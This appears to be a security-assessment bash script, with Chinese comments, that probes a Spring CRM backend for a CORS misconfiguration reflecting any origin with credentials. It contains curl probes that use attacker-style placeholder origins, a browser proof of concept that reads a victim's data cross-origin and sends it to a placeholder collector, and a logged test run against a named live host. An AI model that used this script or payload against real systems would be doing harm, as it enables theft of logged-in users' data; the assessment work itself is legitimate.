#!/usr/bin/env bash
# CORS「任意 Origin 反射 + ACAC:true」取证脚本（Spring 后端 /crm/* 面，含 null 与白名单后缀伪造对照）
# 用法: ./cors_probe_crm.sh https://<target> [/anon/path] [/protected/path]
#   默认 anon      = /crm/front/simulateCustomer/init?platformName=MT4   （匿名可访问，200）
#   默认 protected = /crm/getCustomerInfoByToken                        （需鉴权，401）
# 全部请求匿名、零凭据；脚本自带 Origin 均为占位域，不会真的出网到这些域。
set -u
T="${1:?usage: $0 https://<target> [/anon/path] [/protected/path]}"
A="${2:-/crm/front/simulateCustomer/init?platformName=MT4}"
P="${3:-/crm/getCustomerInfoByToken}"
T="${T%/}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# --noproxy '*' 必须保留：平台代理会污染 CORS 头
C=(curl -sS -k --noproxy '*' -A "$UA" --max-time 20)

HDR='^(HTTP/|access-control-|vary:|content-type|set-cookie:)'
show() { tr -d '\r' < "$1" | grep -iE "$HDR"; }

echo "===== 1) 任意 Origin 反射（匿名端点 $A）====="
"${C[@]}" -H 'Origin: https://evil.example' -D h1.txt -o b1.bin "$T$A"
show h1.txt; echo "[*] body bytes: $(wc -c < b1.bin)"; head -c 300 b1.bin; echo

echo
echo "===== 2) 第二个截然不同的 Origin（排除“恰好白名单了 evil.example”）====="
"${C[@]}" -H 'Origin: https://attacker.test' -D h2.txt -o /dev/null "$T$A"
show h2.txt

echo
echo "===== 3) Origin: null（沙箱 iframe / data: 文档；排除“只反射常规域名”）====="
"${C[@]}" -H 'Origin: null' -D h3.txt -o b3.bin "$T$A"
show h3.txt

echo
echo "===== 4) 白名单后缀伪造：https://<受害域>.evil.example ====="
echo "    （若实现用 endsWith/contains 做校验，此源会被放行；逐字节回显即证明无边界校验）"
HOST=$(echo "$T" | sed -E 's#^https?://##; s#[:/].*$##')
"${C[@]}" -H "Origin: https://${HOST}.evil.example" -D h4.txt -o /dev/null "$T$A"
show h4.txt

echo
echo "===== 5) 对照：不带 Origin（* vs 回显 的实现差异）====="
"${C[@]}" -D h5.txt -o /dev/null "$T$A"
show h5.txt

echo
echo "===== 6) 受保护端点是否同样回显（401 也回显 = 错误语义可跨源读取）====="
"${C[@]}" -H 'Origin: https://evil.example' -D h6.txt -o b6.bin "$T$P"
show h6.txt; head -c 200 b6.bin; echo

echo
echo "===== 7) 预检：任意源 + GET + authorization 头 ====="
"${C[@]}" -X OPTIONS \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Headers: authorization' \
  -D h7.txt -o /dev/null "$T$A"
show h7.txt

cat <<'EOF'

===== 判阳性（三条同时成立）=====
  access-control-allow-origin: <与传入 Origin 逐字节一致>   不是 *
  access-control-allow-credentials: true
  步骤 7 预检 200 且 allow-headers 含 authorization
另外：步骤 3 回 ACAO: null、步骤 4 回显带 .evil.example 的整串 ⇒ 连 null 特判/后缀匹配都没有，是彻底无白名单。

===== 定级（关键）=====
  只有「Cookie/Session 鉴权 + Cookie SameSite=None; Secure」才能把本误配升级为跨源读取登录用户数据。
  若业务 API 只认 Authorization: Bearer/JWT（浏览器不会为跨站请求自动生成该头），记为 low 配置缺陷。
  正常业务响应里若下发无 SameSite 的 JSESSIONID，说明服务端可能同时接受 cookie 会话 —— 这是升级的下一步线索，需单独实测。

===== 浏览器侧 PoC（放在任意可控 origin，受害者在目标域已登录时执行）=====
<script>
fetch('https://<target>/crm/<sensitive>', {credentials:'include'})
  .then(r => r.text())
  .then(t => navigator.sendBeacon('https://<collector>/', t));
</script>
EOF

# ---- 实测记录（2026-11-10T02:26:45Z~02:27Z UTC，匿名、零凭据，curl 7.81 经本机 mitm 代理，8 发）----
# 目标: https://open.wetradefx-cn.com
# 1) GET /crm/front/simulateCustomer/init?platformName=MT4   Origin: https://evil.example
#      HTTP/1.1 200 OK
#      Access-Control-Allow-Origin: https://evil.example
#      Access-Control-Allow-Credentials: true
#      Vary: Origin
#      body: {"code":0,"data":{"depositList":[10000,...],"leverList":["100",...],"cuntryCode":"USA"},"success":true}
# 2) 同上   Origin: null
#      HTTP/1.1 200 OK / Access-Control-Allow-Origin: null / Access-Control-Allow-Credentials: true
# 3) 同上   Origin: https://<victim-domain>.evil.example
#      HTTP/1.1 200 OK / Access-Control-Allow-Origin: <同值整串回显> / Access-Control-Allow-Credentials: true
# 4) GET /crm/getCustomerInfoByToken   Origin: https://evil.example
#      HTTP/1.1 401 Unauthorized
#      Access-Control-Allow-Origin: https://evil.example
#      Access-Control-Allow-Credentials: true
#      body: {"code":401,"message":"Full authentication is required to access this resource"}
#      （原始日志中该 message 尾段被脱敏工具污染，按上下文还原为 resource）
# 5) OPTIONS /crm/front/simulateCustomer/init?platformName=MT4
#      Origin: https://evil.example / ACRM: GET / ACRH: authorization
#      HTTP/1.1 200 OK
#      Access-Control-Allow-Origin: https://evil.example
#      Access-Control-Allow-Credentials: true
#      Access-Control-Allow-Methods: GET
#      Access-Control-Allow-Headers: authorization
#      Access-Control-Max-Age: 3600
